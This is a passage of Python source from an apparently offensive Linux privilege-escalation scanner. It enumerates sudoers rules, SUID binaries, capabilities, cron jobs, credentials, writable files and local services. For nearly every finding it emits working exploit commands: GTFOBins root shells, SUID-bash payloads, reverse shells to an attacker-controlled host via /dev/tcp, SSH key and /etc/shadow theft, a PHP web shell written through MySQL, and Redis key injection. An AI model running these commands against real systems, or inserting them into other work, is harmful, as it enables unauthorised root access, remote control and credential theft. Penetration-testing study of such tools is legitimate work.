                    "  # type: !/bin/bash"],
        "systemctl": [f"echo '[Service]' > /tmp/x.service",
                      "echo 'Type=oneshot' >> /tmp/x.service",
                      "echo 'ExecStart=/bin/bash -c \"chmod +s /bin/bash\"' >> /tmp/x.service",
                      "echo '[Install]' >> /tmp/x.service",
                      "echo 'WantedBy=multi-user.target' >> /tmp/x.service",
                      f"sudo {full_path} link /tmp/x.service",
                      f"sudo {full_path} enable --now x",
                      "/bin/bash -p"],
    }
    return shells.get(name, [f"sudo {full_path}  # check gtfobins.github.io/gtfobins/{name}/#sudo"])

def _parse_sudoers_context(state: State):
    paths = ["/etc/sudoers"] + [p for p in glob.glob("/etc/sudoers.d/*") if os.path.isfile(p)]
    readable = [p for p in paths if os.access(p, os.R_OK)]
    if not readable:
        return

    combined = []
    for path in readable:
        text = _read_text(path)
        if not text:
            continue
        combined.append((path, text))

    secure_path_dirs = []
    for path, text in combined:
        for raw in text.splitlines():
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            ll = line.lower()
            if "nopasswd:" in ll and " all" in ll:
                state.win("crit", f"sudoers NOPASSWD ALL in {path}",
                          "A readable sudoers rule grants passwordless sudo for all commands.",
                          ["sudo -l", "sudo /bin/bash"],
                          proof=[f"grep -n 'NOPASSWD: ALL' {path}"])
            if "setenv" in ll:
                state.win("high", f"sudoers SETENV in {path}",
                          "SETENV is allowed in sudoers. Environment-based pivots may be possible.",
                          ["sudo -l", "sudo VAR=VALUE <allowed_command>"],
                          confidence="likely",
                          proof=[f"grep -n 'SETENV' {path}"])
            if "!root" in ll:
                state.win("high", f"sudoers !root restriction in {path}",
                          "Found a !root Runas restriction. Pair with sudo CVE-2019-14287 version checks.",
                          ["sudo -l", "sudo -u#-1 /bin/bash"],
                          confidence="possible",
                          proof=[f"grep -n '!root' {path}"])
            m = re.search(r'secure_path\s*=\s*"?([^"\n]+)"?', line)
            if m:
                secure_path_dirs.extend([d for d in m.group(1).split(":") if d])
            if "env_keep" in ll and ("ld_preload" in ll or "ld_library_path" in ll):
                state.win("high", f"sudoers env_keep in {path}",
                          "sudoers explicitly preserves LD_PRELOAD/LD_LIBRARY_PATH. Pair with allowed sudo commands.",
                          ["sudo -l", "sudo LD_PRELOAD=/tmp/e.so <allowed_command>"],
                          confidence="likely",
                          proof=[f"grep -n 'env_keep' {path}"])

    writable_secure = [d for d in secure_path_dirs if os.path.isdir(d) and os.access(d, os.W_OK)]
    for d in writable_secure:
        state.win("high", f"Writable sudo secure_path dir: {d}",
                  "A directory from sudo secure_path is writable. This can matter if sudo invokes relative binaries.",
                  [f"ls -la {d}", f"find {d} -maxdepth 1 -type f 2>/dev/null"],
                  confidence="likely",
                  proof=["sudo -V | grep -i secure_path", f"test -w {d} && echo writable"])

    doas_conf = "/etc/doas.conf"
    if os.access(doas_conf, os.R_OK):
        text = _read_text(doas_conf)
        for raw in text.splitlines():
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            ll = line.lower()
            if "permit" in ll and "nopass" in ll:
                state.win("high", "doas nopass rule readable",
                          "A doas rule appears to allow passwordless elevation. Verify exact target command set.",
                          ["doas -n /bin/sh", "cat /etc/doas.conf"],
                          confidence="likely",
                          proof=["command -v doas", "cat /etc/doas.conf"])


# ─────────────────────────────────────────────────────────────────────────────
# [3] SUID / SGID
# ─────────────────────────────────────────────────────────────────────────────
def step_suid(state: State):
    section("[3] SUID / SGID BINARIES")

    SAFE = {
        "/usr/bin/sudo","/usr/bin/passwd","/bin/su","/usr/bin/su",
        "/usr/bin/gpasswd","/usr/bin/chfn","/usr/bin/chsh","/usr/bin/newgrp",
        "/bin/mount","/usr/bin/mount","/bin/umount","/usr/bin/umount",
        "/usr/bin/pkexec",
        "/bin/fusermount","/usr/bin/fusermount",
        "/bin/fusermount3","/usr/bin/fusermount3",
        "/usr/lib/openssh/ssh-keysign",
        "/usr/lib/dbus-1.0/dbus-daemon-launch-helper",
        "/usr/bin/at","/usr/bin/crontab","/usr/bin/wall",
        "/usr/bin/vmware-user-suid-wrapper",
        "/usr/sbin/pppd",
        "/usr/lib/policykit-1/polkit-agent-helper-1",
        "/usr/libexec/polkit-agent-helper-1",
        "/usr/lib/eject/dmcrypt-get-device",
        "/usr/lib/xorg/Xorg.wrap",
        "/usr/lib/snapd/snap-confine",
        "/usr/sbin/unix_chkpwd","/sbin/unix_chkpwd",
        "/usr/lib/utempter/utempter",
        "/usr/bin/ssh-agent","/usr/lib/openssh/ssh-keysign",
    }

    print(f"  {DIM('scanning...')}", end="", flush=True)
    # Single pass for both SUID and SGID. -printf tags each result so we can
    # tell them apart; fall back to two plain finds where -printf is absent
    # (BusyBox / BSD find).
    out = run(r"find / \( -perm -4000 -o -perm -2000 \) -type f "
              r"-printf '%m %p\n' 2>/dev/null", timeout=45)
    tagged = True
    if not out and not getattr(out, "timed_out", False):
        tagged = False
        out = run("find / -perm -4000 -type f 2>/dev/null", timeout=30)
    print()

    timed_out = incomplete(out, "SUID/SGID scan")
    if not out:
        if not timed_out:
            print(f"  {DIM('[-]')}  no SUID/SGID binaries found")
        return

    hits, unknowns, sgid = [], [], []
    for line in out.splitlines():
        if tagged:
            parts = line.split(" ", 1)
            if len(parts) != 2:
                continue
            mode, path = parts
            # Octal mode: 4xxx == setuid, 2xxx == setgid.
            try:
                is_suid = bool(int(mode, 8) & 0o4000)
            except ValueError:
                is_suid = True
        else:
            path, is_suid = line, True

        if path.startswith("/snap/") or path in SAFE:
            continue
        if not is_suid:
            sgid.append(path)
            continue
        name = os.path.basename(path).lower()
        if name in GTFOBINS:
            hits.append(path)
        else:
            unknowns.append(path)

    if sgid:
        print(f"\n  {YEL('[!]')}  {len(sgid)} non-standard SGID binaries "
              f"(group-privileged — check what group they grant):")
        for p in sgid[:15]:
            gt = " " + MAG("[GTFOBins]") if os.path.basename(p).lower() in GTFOBINS else ""
            print(f"      {p}{gt}")
        for p in sgid:
            if os.path.basename(p).lower() in GTFOBINS:
                state.win("high", f"SGID GTFOBins binary: {p}",
                          "Runs with the group's privileges — check gtfobins for the SGID payload.",
                          [f"# gtfobins.github.io/gtfobins/{os.path.basename(p).lower()}/#sgid"],
                          confidence="likely", proof=[f"ls -la {p}"])

    if hits:
        print(f"  {RED('GTFOBins SUID hits:')}")
        for p in hits:
            b = os.path.basename(p).lower()
            exploit = _suid_exploit(b, p, state)
            direct_shell = b in SUID_DIRECT_ROOT_SHELL
            level = "crit" if direct_shell else "high"
            detail = (
                f"{p} has SUID bit and a direct GTFOBins root-shell vector."
                if direct_shell
                else f"{p} has SUID bit and a GTFOBins read/write or helper primitive. Verify the exact path."
            )
            state.win(level, f"SUID GTFOBins: {os.path.basename(p)}", detail, exploit,
                      confidence="confirmed" if direct_shell else "likely",
                      proof=[f"ls -l {p}", f"getcap {p} 2>/dev/null || true"])
            mark = RED("[!!!]") if direct_shell else YEL("[!!]")
            print(f"\n  {mark}  {p}")
            cmd_block(f"exploit ({b})", exploit)
            print(f"  {DIM('ref: gtfobins.github.io/gtfobins/' + b + '/#suid')}")

    if unknowns:
        print(f"\n  {YEL('Non-standard SUID (investigate):')}")
        for p in unknowns:
            state.win("med", f"Non-standard SUID: {p}",
                      "Custom SUID binary — check for relative binary calls or buffer overflow.",
                      [f"strings {p} | grep -v ^/lib",
                       f"ltrace {p} 2>/dev/null",
                       f"strace {p} 2>&1 | grep 'exec\\|open'"],
                      confidence="manual",
                      proof=[f"ls -l {p}", f"file {p}"])
            print(f"  {YEL('[?]')}  {p}")
            cmd_block("investigate", [f"strings {p} | grep -Ev '^/lib|^/usr'",
                                       f"ltrace {p} 2>/dev/null | head -30"])

    if not hits and not unknowns:
        print(f"  {DIM('[-]')}  only standard SUID binaries found")
        cmd_block("manual check",
                  ["find / -perm -4000 -type f 2>/dev/null",
                   "find / -perm -2000 -type f 2>/dev/null  # SGID"])


def _suid_exploit(name: str, path: str, state: State) -> list[str]:
    lh, lp = state.lhost, state.lport
    shells = {
        "find":    [f"{path} . -exec /bin/sh -p \\; -quit"],
        "bash":    [f"{path} -p"],
        "vim":     [f"{path} -c ':python3 import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'",
                    f"  # or: {path} -c ':!/bin/sh -p'"],
        "vi":      [f"{path} -c ':!/bin/sh -p'"],
        "less":    [f"{path} /etc/passwd", "  # then type: !/bin/sh -p"],
        "more":    [f"TERM=xterm {path} /etc/passwd", "  # then type: !/bin/sh -p"],
        "awk":     [f"{path} 'BEGIN {{system(\"/bin/sh -p\")}}'"],
        "env":     [f"{path} /bin/sh -p"],
        "python":  [f"{path} -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'"],
        "python2": [f"{path} -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'"],
        "python3": [f"{path} -c 'import os; os.execl(\"/bin/sh\",\"sh\",\"-p\")'"],
        "perl":    [f"{path} -e 'exec \"/bin/sh\";'"],
        "ruby":    [f"{path} -e 'exec \"/bin/sh -p\"'"],
        "php":     [f"{path} -r 'pcntl_exec(\"/bin/sh\", [\"-p\"]);'"],
        "lua":     [f"{path} -e 'os.execute(\"/bin/sh -p\")'"],
        "node":    [f"{path} -e 'require(\"child_process\").spawn(\"/bin/sh\",[\"-p\"],{{stdio:[0,1,2]}})'"],
        "nmap":    [f"echo 'os.execute(\"/bin/sh -p\")' > /tmp/n.nse",
                    f"{path} --script=/tmp/n.nse"],
        "tar":     [f"{path} -cf /dev/null /dev/null --checkpoint=1 "
                    f"--checkpoint-action=exec='/bin/sh -p'"],
        "cp":      ["# file-write primitive, not an automatic shell",
                    "cp /etc/passwd /tmp/passwd.bak",
                    "# edit /tmp/passwd.bak to add a uid=0 user, then:",
                    f"{path} /tmp/passwd.bak /etc/passwd"],
        "dd":      ["# read /etc/shadow:",
                    f"{path} if=/etc/shadow 2>/dev/null",
                    "# file-write primitive; prepare a full replacement carefully before writing sensitive files",
                    f"{path} if=/tmp/replacement of=/etc/target_file"],
        "strace":  [f"{path} -o /dev/null /bin/sh -p"],
        "socat":   [f"{path} stdin exec:/bin/sh,pty,stderr,setsid,sigint,sane"],
        "screen":  [f"{path} /bin/sh -p"],
        "docker":  [f"{path} run -v /:/mnt --rm -it alpine chroot /mnt sh"],
    }
    return shells.get(name, [f"{path}  # check: gtfobins.github.io/gtfobins/{name}/#suid"])


# ─────────────────────────────────────────────────────────────────────────────
# [4] CAPABILITIES
# ─────────────────────────────────────────────────────────────────────────────
def step_capabilities(state: State):
    section("[4] CAPABILITIES")

    print(f"  {DIM('scanning...')}", end="", flush=True)
    out = run("getcap -r / 2>/dev/null", timeout=30)
    print()

    if not out:
        degraded = incomplete(out, "capability scan")
        if not degraded and not _which("getcap"):
            # libcap-bin absent on minimal targets. Saying "no capabilities"
            # here would be a flat false negative, so say what we actually know.
            degraded = True
            print(f"  {YEL('[!]')}  getcap not installed — cannot enumerate file "
                  f"capabilities. This is NOT a clean result.")
            capeff = ""
            for line in _read_text("/proc/self/status").splitlines():
                if line.startswith("CapEff:"):
                    capeff = line.split()[-1]
                    break
            if capeff:
                print(f"      our own CapEff = {capeff}"
                      + (f"  {RED('(FULL CAPS — you are effectively root)')}"
                         if capeff.strip("0") in ("3fffffffff", "1ffffffffff") else ""))
        if not degraded:
            print(f"  {DIM('[-]')}  no capabilities found")
        cmd_block("manual check", ["getcap -r / 2>/dev/null",
                                    "cat /proc/self/status | grep Cap",
                                    "# no getcap? pull a static one from Kali via markserve"])
        return

    NET_RAW_SAFE = {"ping","ping6","traceroute","traceroute6","mtr","mtr-packet",
                    "traceroute6.iputils","ping.iputils","arping","clockdiff"}

    for line in out.splitlines():
        path0 = line.split()[0] if line.split() else ""
        if path0.startswith("/snap/"):
            print(f"  {DIM(line)}")
            continue
        print(f"  {line}")
        ll = line.lower()
        for cap in DANGEROUS_CAPS:
            if cap not in ll: continue
            b = os.path.basename(path0).lower()
            path = path0
            # cap_net_raw on standard network tools is expected, not exploitable
            if cap == "cap_net_raw" and b in NET_RAW_SAFE:
                continue
            exploit = _cap_exploit(b, path, cap, state)
            in_gtfo = b in GTFOBINS
            level = "crit" if in_gtfo else "high"
            conf  = "confirmed" if in_gtfo else "manual"
            desc = (f"{b} has {cap} — GTFOBins exploit available." if in_gtfo
                    else f"{b} has {cap} — no known GTFOBins vector; investigate manually.")
            state.win(level, f"Cap {cap} on {b}", desc, exploit, confidence=conf)
            mark = RED("[!!!]") if in_gtfo else YEL("[!!]")
            print(f"    {mark}  {cap}  {'(GTFOBins)' if in_gtfo else '(investigate)'}")
            cmd_block(f"exploit ({b} + {cap})", exploit)
            break


def _cap_exploit(name: str, path: str, cap: str, state: State) -> list[str]:
    lh, lp = state.lhost, state.lport
    if "cap_setuid" in cap:
        exploits = {
            "python3": [f"{path} -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"],
            "python2": [f"{path} -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"],
            "python":  [f"{path} -c 'import os; os.setuid(0); os.system(\"/bin/bash\")'"],
            "perl":    [f"{path} -e 'use POSIX; setuid(0); exec \"/bin/bash\"'"],
            "ruby":    [f"{path} -e 'Process::Sys.setuid(0); exec \"/bin/bash\"'"],
            "node":    [f"{path} -e 'process.setuid(0); require(\"child_process\")"
                        f".spawn(\"/bin/bash\",{{stdio:[0,1,2]}})'"],
            "vim":     [f"{path} -c ':py3 import os; os.setuid(0); os.execl(\"/bin/sh\",\"sh\",\"-c\",\"reset; exec sh\")'"],
        }
        return exploits.get(name, [f"{path}  # setuid(0) then exec /bin/bash"])

    if "cap_dac_read_search" in cap:
        return [f"{path}  # can read any file as any user",
                f"# example (tar): {path} czf /tmp/shadow.tar /etc/shadow 2>/dev/null && tar xf /tmp/shadow.tar",
                f"# example (openssl): openssl smime -encrypt -in /etc/shadow ..."]

    return [f"{path}  # {cap} — check gtfobins.github.io/gtfobins/{name}/#capabilities"]


# ─────────────────────────────────────────────────────────────────────────────
# [5] CRON JOBS
# ─────────────────────────────────────────────────────────────────────────────
def _cron_path_from_lines(lines: list[str]) -> list[str]:
    for line in lines:
        m = re.match(r'^\s*PATH\s*=\s*(.+?)\s*$', line)
        if not m:
            continue
        raw = m.group(1).strip().strip("'\"")
        return [p for p in raw.split(":") if p]
    return []

def step_cron(state: State):
    section("[5] CRON JOBS")

    # Crontab-format files: have "min hour day month weekday [user] cmd" lines
    # → parse for PATH hijack and writable scripts
    crontab_files = ["/etc/crontab"] + glob.glob("/etc/cron.d/*") + glob.glob("/var/spool/cron/crontabs/*")

    # Script files: shell scripts run directly by cron daemon
    # → only check if writable; do NOT parse content as cron entries
    script_dirs = (glob.glob("/etc/cron.hourly/*") +
                   glob.glob("/etc/cron.daily/*")  +
                   glob.glob("/etc/cron.weekly/*") +
                   glob.glob("/etc/cron.monthly/*"))

    found = False

    # ── parse crontab-format files ────────────────────────────────────────────
    for cf in crontab_files:
        if not os.path.isfile(cf): continue
        try:
            lines = [l for l in open(cf).read().splitlines()
                     if l.strip() and not l.strip().startswith("#")]
        except Exception:
            continue
        if not lines: continue
        cron_path = _cron_path_from_lines(lines)
        found = True
        print(f"\n  {CYN(cf)}")
        if cron_path:
            writable = [p for p in cron_path if os.path.isdir(p) and os.access(p, os.W_OK)]
            path_note = ":".join(cron_path)
            print(f"    {DIM('PATH=')} {path_note}")
            if writable:
                print(f"    {YEL('[!]')}  writable cron PATH dirs: {', '.join(writable)}")
        for line in lines:
            print(f"    {line}")
            _audit_cron_line(line, cf, state, cron_path)

    # ── check script files for writability only ───────────────────────────────
    lh, lp = state.lhost, state.lport
    writable_scripts = []
    existing_scripts = []
    for sf in script_dirs:
        if not os.path.isfile(sf): continue
        existing_scripts.append(sf)
        if os.access(sf, os.W_OK):
            writable_scripts.append(sf)

    if existing_scripts:
        found = True
        print(f"\n  {DIM(f'cron scripts ({len(existing_scripts)} in cron.hourly/daily/weekly/monthly):')}")
        if writable_scripts:
            for sf in writable_scripts:
                state.win("crit", f"Writable cron script: {sf}",
                          f"Cron runs {sf} as root and you can write to it. Append a reverse shell.",
                          [f"echo 'bash -i >& /dev/tcp/{lh}/{lp} 0>&1' >> {sf}",
                           f"# listener: nc -lvnp {lp}"])
                print(f"  {RED('[!!!]')}  WRITABLE: {sf}")
        else:
            print(f"  {DIM('  [-]  none writable')}")
            print(f"  {DIM('  tip: ls -la /etc/cron.daily/ to see ownership')}")

    timers = run("systemctl list-timers --no-pager 2>/dev/null | grep -v '^0 timers' | head -10")
    if timers:
        print(f"\n  {CYN('systemd timers:')}")
        for l in timers.splitlines():
            print(f"    {DIM(l)}")

    if not found:
        print(f"  {DIM('[-]')}  no cron entries readable")

    cmd_block("manual check", [
        "cat /etc/crontab",
        "ls -la /etc/cron.*",
        "crontab -l 2>/dev/null",
        "ls /var/spool/cron/crontabs/ 2>/dev/null",
        "systemctl list-timers --no-pager",
    ])


def _audit_cron_line(line: str, source: str, state: State, cron_path: list[str] | None = None):
    parts = line.split()
    # Skip variable assignment lines (SHELL=, PATH=, MAILTO=, etc.)
    if re.match(r'^[A-Z_]+=', line): return
    # /etc/crontab and /etc/cron.d/* have an extra username column before the command
    has_user_col = (source == "/etc/crontab" or source.startswith("/etc/cron.d/"))
    if parts and parts[0].startswith("@"):
        if len(parts) < (3 if has_user_col else 2): return
        cmd_start = 2 if has_user_col else 1
    else:
        if len(parts) < 6: return
        cmd_start = 6 if has_user_col else 5
    cmd_parts = parts[cmd_start:] if len(parts) > cmd_start else []
    lh, lp = state.lhost, state.lport
    cron_path = cron_path or []
    writable_path_dirs = [p for p in cron_path if os.path.isdir(p) and os.access(p, os.W_OK)]

    for part in cmd_parts:
        if part.startswith("/") and (part.endswith(".sh") or part.endswith(".py")):
            if os.path.isfile(part) and os.access(part, os.W_OK):
                state.win("crit", f"Writable cron script: {part}",
                          f"Cron runs {part} as root and you can write to it. Append a reverse shell.", [
                    f"# option 1 — SUID bash:",
                    f"echo '#!/bin/bash' > {part}",
                    f"echo 'chmod +s /bin/bash' >> {part}",
                    f"# wait for cron, then: /bin/bash -p",
                    f"",
                    f"# option 2 — reverse shell:",
                    f"echo 'bash -i >& /dev/tcp/{lh}/{lp} 0>&1' >> {part}",
                    f"# listen: nc -lvnp {lp}",
                ])
                print(f"    {RED('[!!!]')}  WRITABLE: {part}")
                cmd_block("exploit", [
                    f"echo 'bash -i >& /dev/tcp/{lh}/{lp} 0>&1' >> {part}",
                    f"# listener: nc -lvnp {lp}",
                    f"# or: echo 'chmod +s /bin/bash' >> {part} && /bin/bash -p",
                ])

            parent = os.path.dirname(part)
            if parent and os.path.isdir(parent) and os.access(parent, os.W_OK):
                state.win("high", f"Writable cron dir: {parent}", f"can replace {part}", [
                    f"# replace the script:",
                    f"echo 'bash -i >& /dev/tcp/{lh}/{lp} 0>&1' > {part}",
                    f"chmod +x {part}",
                ])
                print(f"    {YEL('[!!]')}  writable dir: {parent}")

        if re.match(r'^[a-zA-Z][a-zA-Z0-9_-]{1,}$', part) and "/" not in part:
            if part.lower() in SHELL_KEYWORDS: continue
            if writable_path_dirs:
                drop_dir = writable_path_dirs[0]
                state.win("high", f"Cron PATH hijack: {part}",
                          f"Cron calls '{part}' without full path and {drop_dir} is writable in cron PATH.",
                          [f"echo '#!/bin/bash' > {drop_dir}/{part}",
                           f"echo 'chmod +s /bin/bash' >> {drop_dir}/{part}",
                           f"chmod +x {drop_dir}/{part}",
                           "# wait for cron, then: /bin/bash -p"])
                print(f"    {YEL('[!!]')}  relative binary: {part}  → writable PATH dir {drop_dir}")
            else:
                state.win("med", f"Relative binary in cron: {part}",
                          "Cron uses a relative command, but no writable cron PATH dir was confirmed.",
                          ["# inspect PATH in the crontab",
                           f"# if a writable dir appears before the real binary, drop: {part}"])
                print(f"    {DIM('[?]')}  relative binary: {part}  (no writable cron PATH dir confirmed)")


# ─────────────────────────────────────────────────────────────────────────────
# [6] CREDENTIALS
# ─────────────────────────────────────────────────────────────────────────────
def step_creds(state: State):
    section("[6] CREDENTIAL HUNTING")

    # bash_history
    hist_re = re.compile(r'(pass|secret|token|key|curl.*-[uU]|mysql|psql|ssh.*@|scp|sudo )', re.I)
    for hist in glob.glob("/home/*/.bash_history") + ["/root/.bash_history"]:
        if not os.access(hist, os.R_OK): continue
        try:
            lines = [l for l in open(hist, errors="replace").read().splitlines() if l.strip()]
        except Exception:
            continue
        if not lines:
            continue
        cred_hits = [l for l in lines if hist_re.search(l)]
        print(f"\n  {YEL('[hist]')}  {hist}  {DIM(f'({len(lines)} cmds)')}")
        if cred_hits:
            state.win("high", f"Credentials in bash_history: {hist}",
                      cred_hits[0][:120], [f"cat {hist}"])
            print(f"  {YEL('[!]')}  credential/sensitive lines:")
            for l in cred_hits[:8]:
                print(f"    {YEL(l[:120])}")
        # always show last 15 commands for context
        recent = lines[-15:]
        if recent != cred_hits[:15]:
            print(f"  {DIM('last commands:')}")
            for l in recent:
                print(f"    {DIM(l[:120])}")

    # SSH keys
    _key_globs = []
    for base in ("/home/*", "/root", "/var/lib/*", "/srv/*", "/opt/*", "/Users/*"):
        _key_globs += [f"{base}/.ssh/id_*", f"{base}/.ssh/*.pem", f"{base}/.ssh/identity"]
    _key_globs.append("/etc/ssh/ssh_host_*_key")
    for key in sorted({k for g in _key_globs for k in glob.glob(g)}):
        # endswith, not `"pub" in key` — the substring test skipped every key
        # under a path like /home/republic/ or /home/pubadmin/.
        if key.endswith(".pub") or not os.path.isfile(key) or not os.access(key, os.R_OK):
            continue
        state.win("crit", f"SSH private key: {key}",
                  "Readable private key — copy to Kali and SSH in directly, no password needed.", [
            f"cat {key}",
            f"# copy to kali, then: chmod 600 id_rsa",
            f"# ssh -i id_rsa user@TARGET",
        ])
        print(f"  {RED('[!!!]')}  SSH private key readable: {key}")
        cmd_block("exploit", [f"cat {key}", "# chmod 600 id_rsa on kali, ssh -i id_rsa user@IP"])

    # Config / env files
    print(f"\n  {DIM('scanning config files...')}", end="", flush=True)
    scanned: set[str] = set()
    for base in ("/var/www", "/opt", "/home", "/srv", "/etc"):
        # Non-PHP config formats — scan all matching files
        for ext in ("*.env",".env","*.conf","*.cfg","*.ini","*.yml","*.yaml","*.xml"):
            for path in glob.glob(f"{base}/**/{ext}", recursive=True):
                if path in scanned or not os.path.isfile(path) or os.path.getsize(path) > 512000:
                    continue
                scanned.add(path)
                _scan_file_for_creds(path, state)
        # PHP — only scan files with config-like names, skip vendor/plugin dirs
        for path in glob.glob(f"{base}/**/*.php", recursive=True):
            if os.path.basename(path) not in CONFIG_NAMES:
                continue
            if any(seg in path for seg in ("/plugins/", "/vendor/", "/node_modules/", "/themes/")):
                continue
            if path in scanned or not os.path.isfile(path) or os.path.getsize(path) > 512000:
                continue
            scanned.add(path)
            _scan_file_for_creds(path, state)
    print()

    cmd_block("manual check", [
        "find / -name '.env' -readable 2>/dev/null",
        "find /var/www -name '*.php' -readable 2>/dev/null | xargs grep -l 'password' 2>/dev/null",
        "cat ~/.bash_history",
        "find / -name 'id_rsa' -readable 2>/dev/null",
        "cat /etc/mysql/debian.cnf 2>/dev/null",
    ])


def _scan_file_for_creds(path: str, state: State):
    try:
        content = open(path, errors="replace").read(16384)
    except Exception:
        return
    for pat in CRED_PATTERNS:
        for m in re.finditer(pat, content, re.I):
            val = (m.group(1) if m.lastindex else m.group(0)).strip().strip("'\"")
            if val.lower() in NOISY or len(val) < 6: continue
            if any(c in val for c in ('%', '$', '{', '<', '>', '?', '*')): continue
            state.win("high", f"Credential in {path}", m.group(0)[:80])
            if state._loot:
                state._loot.cred("markpeas", path, "credential", val[:80])
            print(f"\n  {YEL('[cred]')}  {path}")
            print(f"           {DIM(m.group(0)[:100])}")
            return


# ─────────────────────────────────────────────────────────────────────────────
# [7] WRITABLE FILES / PATH HIJACK
# ─────────────────────────────────────────────────────────────────────────────
def step_writable(state: State):
    section("[7] WRITABLE FILES / PATH HIJACK")

    path_dirs = os.environ.get("PATH", "").split(":")
    print(f"  {DIM('$PATH:')}  {':'.join(path_dirs)}")
    for d in path_dirs:
        if d and os.path.isdir(d) and os.access(d, os.W_OK):
            state.win("med", f"Writable user $PATH dir: {d}",
                      f"{d} is in your current PATH and writable. This matters only if a root-run script reuses this PATH.",
                      [f"# find binaries called without full path (check cron/scripts)",
                       f"echo '#!/bin/bash' > {d}/BINARY_NAME",
                       f"echo 'bash -i >& /dev/tcp/{state.lhost}/{state.lport} 0>&1' >> {d}/BINARY_NAME",
                       f"chmod +x {d}/BINARY_NAME"])
            print(f"  {YEL('[?]')}  writable user PATH dir: {d}")

    print(f"\n  {DIM('scanning world-writable files...')}", end="", flush=True)
    home = os.path.expanduser("~").rstrip("/")
    out = run(f"find / -writable -not -path '/tmp/*' -not -path '/proc/*' "
              f"-not -path '/sys/*' -not -path '/dev/*' -not -path '/run/*' "
              f"-not -path '{home}/*' "
              f"-type f 2>/dev/null | head -50", timeout=30)
    print()

    INTERESTING = ("cron","init","service","start","boot",".sh",".py",".rb",
                   "/etc/","www","html","nginx","apache","supervisor","backup")
    for p in (out.splitlines() if out else []):
        if any(kw in p for kw in INTERESTING):
            state.win("high", f"Writable interesting file: {p}", "")
            print(f"  {YEL('[!]')}  {p}")
        elif not state.exam:
            print(f"  {DIM('[w]')}  {p}")

    # Root-owned files the current user can write to — almost always exploitable
    print(f"\n  {DIM('scanning for root-owned writable files...')}", end="", flush=True)
    rw_out = run(
        "find / -user root -writable -type f 2>/dev/null "
        "| grep -Ev '^/tmp/|^/proc/|^/sys/|^/dev/|^/run/|^/snap/' | head -30",
        timeout=30
    )
    print()
    for f in (rw_out.splitlines() if rw_out else []):
        if f.endswith(".py"):
            state.win("crit", f"Root-owned writable Python script: {f}",
                      "You can write to a root-owned Python file — overwrite it with a reverse shell.",
                      [f"echo 'import os; os.system(\"chmod +s /bin/bash\")' >> {f}",
                       "/bin/bash -p"],
                      confidence="confirmed")
            print(f"  {RED('[!!!]')}  {f}  {DIM('← root-owned + writable .py!')}")
        elif any(f.endswith(e) for e in (".sh", ".rb", ".pl")):
            state.win("crit", f"Root-owned writable script: {f}",
                      "Writable root-owned script — append reverse shell payload.",
                      [f"echo 'chmod +s /bin/bash' >> {f}", "/bin/bash -p"],
                      confidence="confirmed")
            print(f"  {RED('[!!!]')}  {f}  {DIM('← root-owned + writable script!')}")
        else:
            state.win("high", f"Root-owned writable file: {f}",
                      "Root owns this file and you can write to it.",
                      [f"ls -la {f}"], confidence="confirmed")
            print(f"  {YEL('[!]')}  {f}  {DIM('← root-owned + writable')}")

    if not rw_out:
        print(f"  {DIM('[-]')}  no root-owned writable files outside /tmp")

    # startup / service / motd / logrotate scripts run as root
    svc_candidates = (["/etc/rc.local", "/etc/rc.d/rc.local"] +
                      glob.glob("/etc/init.d/*") +
                      glob.glob("/etc/update-motd.d/*") +
                      glob.glob("/etc/logrotate.d/*"))
    writable_svcs = [p for p in svc_candidates if os.path.isfile(p) and os.access(p, os.W_OK)]
    if writable_svcs:
        print(f"\n  {RED('Writable startup / service / motd / logrotate scripts:')}")
        for p in writable_svcs:
            tag = ("motd"      if "motd"      in p else
                   "logrotate" if "logrotate" in p else
                   "rc.local"  if "rc"        in p else "init.d")
            state.win("crit", f"Writable {tag}: {p}",
                      f"{p} runs as root — append SUID bash or reverse shell.",
                      [f"echo 'chmod +s /bin/bash' >> {p}",
                       "# wait for trigger, then: /bin/bash -p"])
            print(f"  {RED('[!!!]')}  {p}  ({tag})")

    cmd_block("manual check", [
        "find / -writable -type f 2>/dev/null | grep -v '/tmp\\|/proc\\|/sys\\|/dev\\|/run'",
        "find / -writable -type d 2>/dev/null | grep -v '/tmp\\|/proc\\|/sys\\|/dev\\|/run'",
        "ls -la /etc/init.d/ /etc/update-motd.d/ /etc/logrotate.d/ 2>/dev/null",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# [8] NETWORK / NFS
# ─────────────────────────────────────────────────────────────────────────────
def step_network(state: State):
    section("[8] NETWORK / INTERNAL SERVICES / NFS")

    out = run("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null")
    if out:
        print(out)

    svc_exploits = {
        ":3306": ("MySQL",         ["mysql -u root -h 127.0.0.1 2>/dev/null  # no password",
                                    "mysql -u root -p -h 127.0.0.1  # try blank / root / toor",
                                    "# Once in: SELECT User,Password FROM mysql.user; or USE mysql; SELECT * FROM user;",
                                    "# File read: SELECT LOAD_FILE('/etc/shadow');",
                                    "# File write (if FILE priv): SELECT '<?php system($_GET[c]); ?>' INTO OUTFILE '/var/www/html/shell.php';"]),
        ":5432": ("PostgreSQL",    ["psql -U postgres -h 127.0.0.1  # try blank password",
                                    "# Once in: \\l to list DBs, COPY (SELECT '') TO PROGRAM 'id' (RCE if superuser)"]),
        ":6379": ("Redis",         ["redis-cli -h 127.0.0.1 info",
                                    "# Config write trick: redis-cli config set dir /root/.ssh && redis-cli config set dbfilename authorized_keys",
                                    "# Then: redis-cli set crackit '\\nssh-rsa YOURKEY\\n' && redis-cli save"]),
        ":27017":("MongoDB",       ["mongo --host 127.0.0.1 --eval 'db.adminCommand({listDatabases:1})'",
                                    "# No auth: mongo --host 127.0.0.1"]),
        ":11211":("Memcached",     ["echo 'stats items' | nc 127.0.0.1 11211"]),
        ":8080": ("HTTP-alt",      ["curl -s http://127.0.0.1:8080/  # check for admin panel"]),
        ":8443": ("HTTPS-alt",     ["curl -sk https://127.0.0.1:8443/"]),
        ":8000": ("HTTP-dev",      ["curl -s http://127.0.0.1:8000/  # dev server, may expose admin"]),
        ":9200": ("Elasticsearch", ["curl -s http://127.0.0.1:9200/_cat/indices"]),
        ":5000": ("Flask/dev",     ["curl -s http://127.0.0.1:5000/"]),
        ":3000": ("Node/Rails",    ["curl -s http://127.0.0.1:3000/"]),
    }

